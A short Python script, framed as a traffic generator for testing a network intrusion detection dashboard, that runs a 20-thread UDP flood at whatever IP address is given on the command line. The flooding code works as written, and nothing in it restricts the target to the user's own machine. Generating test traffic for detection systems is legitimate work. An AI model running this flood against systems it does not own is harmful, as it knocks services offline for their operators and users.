import socket
import threading
import time
import sys

def flood_worker(target_ip, target_port, duration):
    end_time = time.time() + duration
    # UDP Flood is very effective for generating massive packet counts quickly
    payload = b"X" * 1024 
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    while time.time() < end_time:
        try:
            s.sendto(payload, (target_ip, target_port))
        except Exception:
            pass

def simulate_ddos(target_ip, target_port=5000, duration=5):
    print(f"[*] Starting DDoS (UDP Flood) simulation against {target_ip}:{target_port} for {duration} seconds...")
    print("[!] Watch your NIDS Dashboard Live Traffic graph spike!")
    
    threads = []
    # 20 threads blasting UDP packets for 5 seconds
    for _ in range(20):
        t = threading.Thread(target=flood_worker, args=(target_ip, target_port, duration))
        threads.append(t)
        t.start()
        
    for t in threads:
        t.join()
        
    print("[+] DDoS simulation complete! (Check the dashboard for Critical alerts)")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python simulate_ddos.py <YOUR_LOCAL_IP>")
        print("Example: python simulate_ddos.py 192.168.1.100")
        sys.exit(1)
    simulate_ddos(sys.argv[1])
